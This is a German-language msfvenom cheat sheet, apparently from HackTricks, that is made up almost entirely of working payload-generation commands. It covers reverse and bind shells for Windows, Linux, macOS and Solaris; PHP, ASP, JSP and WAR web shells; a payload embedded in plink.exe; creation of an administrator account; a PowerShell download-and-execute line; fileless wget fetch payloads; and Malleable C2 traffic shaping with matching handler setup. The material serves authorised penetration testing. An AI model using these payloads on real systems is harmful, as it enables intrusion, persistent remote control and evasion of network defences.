# <span class="translation-source-anchor" id="msfvenom---cheatsheet"></span>MSFVenom – Spickzettel

{{#include ../../banners/hacktricks-training.md}}

---

## <span class="translation-source-anchor" id="basic-msfvenom"></span>Grundlagen zu msfvenom

`msfvenom -p <PAYLOAD> -e <ENCODER> -f <FORMAT> -i <ENCODE COUNT> LHOST=<IP>`

Verwende `-a`, um die Payload-Architektur auszuwählen, und `--platform`, um die Zielplattform auszuwählen.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="listing"></span>Auflisten

```bash
msfvenom -l payloads #Payloads
msfvenom -l encoders #Encoders
```

Mit diesen Befehlen werden die im installierten Framework verfügbaren Payload- und Encoder-Module aufgelistet.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="common-params-when-creating-a-shellcode"></span>Gängige Parameter beim Erstellen von Shellcode

```bash
-b "\x00\x0a\x0d"
-f c
-e x86/shikata_ga_nai -i 5
EXITFUNC=thread
PrependSetuid=True #Use this to create a shellcode that will execute something with SUID
```

Mit den hier gezeigten Flags werden unzulässige Zeichen, Ausgabeformat, Encoder und Anzahl der Kodierungsdurchläufe ausgewählt.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="https-meterpreter-traffic-shaping"></span>HTTP(S)-Traffic-Shaping für Meterpreter

Metasploit 6.5 hat die Option `MALLEABLEC2` für gestufte und stufenlose Meterpreter-Reverse-Payloads über HTTP(S) eingeführt. Mit dem Profil lassen sich URIs, User-Agents, Anfrage- und Antwortheader, die Platzierung der Verbindungs-ID sowie unterstützte Kodierungen und Wrapper für den Nachrichtentext ändern. Sowohl die generierte Payload als auch ihr Handler müssen **dasselbe lokale Profil** laden. Die anfängliche Anfrage einer gestuften Payload für die Meterpreter-Stufe wird nicht angepasst. Verwende daher eine stufenlose Payload wie `windows/x64/meterpreter_reverse_https`, wenn auch die erste Anfrage dem Profil entsprechen muss.<sup>[[3]](#references)</sup>

```bash
msfvenom -p windows/x64/meterpreter_reverse_https \
  LHOST=10.10.10.10 LPORT=443 MALLEABLEC2=/opt/profiles/web.profile \
  -f exe -o reverse_https.exe
```

Konfiguriere den passenden Handler mit derselben Payload und demselben Profil:<sup>[[3]](#references)</sup>

```text
use exploit/multi/handler
set payload windows/x64/meterpreter_reverse_https
set LHOST 10.10.10.10
set LPORT 443
set MALLEABLEC2 /opt/profiles/web.profile
run
```

Nur die als implementiert dokumentierten Direktiven wirken sich auf den Traffic aus. Nicht unterstützte Profilblöcke können zwar erfolgreich geparst werden, bleiben aber wirkungslos.<sup>[[3]](#references)</sup>

## **Windows**

### **Reverse-Shell**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > reverse.exe
```

### Bind-Shell

```bash
msfvenom -p windows/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f exe > bind.exe
```

### <span class="translation-source-anchor" id="create-user"></span>Benutzer erstellen

```bash
msfvenom -p windows/adduser USER=attacker PASS=attacker@123 -f exe > adduser.exe
```

### CMD-Shell

```bash
msfvenom -p windows/shell/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > prompt.exe
```

### <span class="translation-source-anchor" id="execute-command"></span>**Befehl ausführen**

```bash
msfvenom -a x86 --platform Windows -p windows/exec CMD="powershell \"IEX(New-Object Net.webClient).downloadString('http://IP/nishang.ps1')\"" -f exe > pay.exe
msfvenom -a x86 --platform Windows -p windows/exec CMD="net localgroup administrators shaun /add" -f exe > pay.exe
```

### Encoder

```bash
msfvenom -p windows/meterpreter/reverse_tcp -e shikata_ga_nai -i 3 -f exe > encoded.exe
```

> **Kodierung umgeht keine Virenschutzsoftware:** Encoder wie `x86/shikata_ga_nai` sind hauptsächlich dazu gedacht, Einschränkungen durch unzulässige Zeichen zu erfüllen. Wiederholte Kodierung ist keine zuverlässige Methode, um Virenschutzsoftware zu umgehen.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="embedded-inside-executable"></span>In eine ausführbare Datei eingebettet

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -x /usr/share/windows-binaries/plink.exe -f exe -o plinkmeter.exe
```

## Linux-Payloads

### Reverse Shell

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f elf > reverse.elf
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f elf > shell.elf
```

### Bind Shell

```bash
msfvenom -p linux/x86/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f elf > bind.elf
```

### SunOS (Solaris)

```bash
msfvenom --platform=solaris --payload=solaris/x86/shell_reverse_tcp LHOST=(ATTACKER IP) LPORT=(ATTACKER PORT) -f elf -e x86/shikata_ga_nai -b '\x00' > solshell.elf
```

## **MAC-Payloads**

### **Reverse Shell:**

```bash
msfvenom -p osx/x86/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f macho > reverse.macho
```

### **Bind Shell**

```bash
msfvenom -p osx/x86/shell_bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f macho > bind.macho
```

## <span class="translation-source-anchor" id="web-based-payloads"></span>**Webbasierte Payloads**

### **PHP**

#### Reverse-Shel**l**

```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST=<IP> LPORT=<PORT> -f raw > shell.php
cat shell.php | pbcopy && echo '<?php ' | tr -d '\n' > shell.php && pbpaste >> shell.php
```

### ASP/x

#### Reverse-Shell

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f asp >reverse.asp
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f aspx >reverse.aspx
```

### JSP

#### Reverse-Shell

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f raw> reverse.jsp
```

### WAR

#### Reverse Shell

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f war > reverse.war
```

### NodeJS

```bash
msfvenom -p nodejs/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port)
```

## <span class="translation-source-anchor" id="script-language-payloads"></span>**Payloads in Skriptsprachen**

### **Perl**

```bash
msfvenom -p cmd/unix/reverse_perl LHOST=(IP Address) LPORT=(Your Port) -f raw > reverse.pl
```

### **Python**

```bash
msfvenom -p cmd/unix/reverse_python LHOST=(IP Address) LPORT=(Your Port) -f raw > reverse.py
```

### **Bash**

```bash
msfvenom -p cmd/unix/reverse_bash LHOST=<Local IP Address> LPORT=<Local Port> -f raw > shell.sh
```

## <span class="translation-source-anchor" id="fetch-payload-adapters"></span>Fetch-Payload-Adapter

Fetch-Payloads erzeugen einen Befehl, mit dem ein verfügbares Hilfsprogramm auf dem Zielsystem eine zugrunde liegende native Payload herunterlädt und ausführt. Ihre Namen folgen `cmd/<platform>/<fetch-protocol>/<served-payload>`; HTTP(S)-, SMB- und TFTP-Adapter sind verfügbar. Die Auswahl des Downloadprogramms hängt von der Zielplattform ab.<sup>[[2]](#references)</sup>

Erzeugen Sie beispielsweise einen Linux-Befehl mit `wget`, der eine x64-Meterpreter-Payload von Port 8080 abruft und die Verbindung über Port 4444 zurückleitet:<sup>[[2]](#references)</sup>

```bash
msfvenom -p cmd/linux/http/x64/meterpreter/reverse_tcp \
  FETCH_COMMAND=WGET FETCH_SRVHOST=10.10.10.10 FETCH_SRVPORT=8080 \
  LHOST=10.10.10.10 LPORT=4444 -f raw
```

Starten Sie den **Fetch-Handler** mit denselben Einstellungen. Er stellt die generierte ELF-Datei bereit und startet außerdem den Handler für die bereitgestellte Meterpreter-Payload:<sup>[[2]](#references)</sup>

```text
use payload/cmd/linux/http/x64/meterpreter/reverse_tcp
set FETCH_COMMAND WGET
set FETCH_SRVHOST 10.10.10.10
set FETCH_SRVPORT 8080
set LHOST 10.10.10.10
set LPORT 4444
to_handler
```

Zu den nützlichen Optionen gehören `FETCH_PIPE=true`, um, sofern unterstützt, einen kürzeren HTTP(S)-Befehl auszugeben, sowie `FETCH_FILELESS=shell`, `shell-search` oder `python3.8+`, um ein Linux-ELF aus einem anonymen Dateideskriptor auszuführen. Dateilose Modi erfordern Linux-Kernel 3.17 oder höher; prüfe den genauen Adapter mit `msfvenom -p <FETCH_PAYLOAD> --list-options`, da die unterstützten Kombinationen variieren.<sup>[[2]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [So verwendest du msfvenom](https://github.com/rapid7/metasploit-framework/wiki/How-to-use-msfvenom/eb69bce6cf0d2ba0e876c57b87793bf31c915bb7)
- [2] [So verwendest du Fetch-Payloads](https://docs.metasploit.com/docs/development/developing-modules/guides/how-to-use-fetch-payloads.html)
- [3] [Flexible C2-Profile](https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter-malleable-c2-profiles.html)
{{#include ../../banners/hacktricks-training.md}}
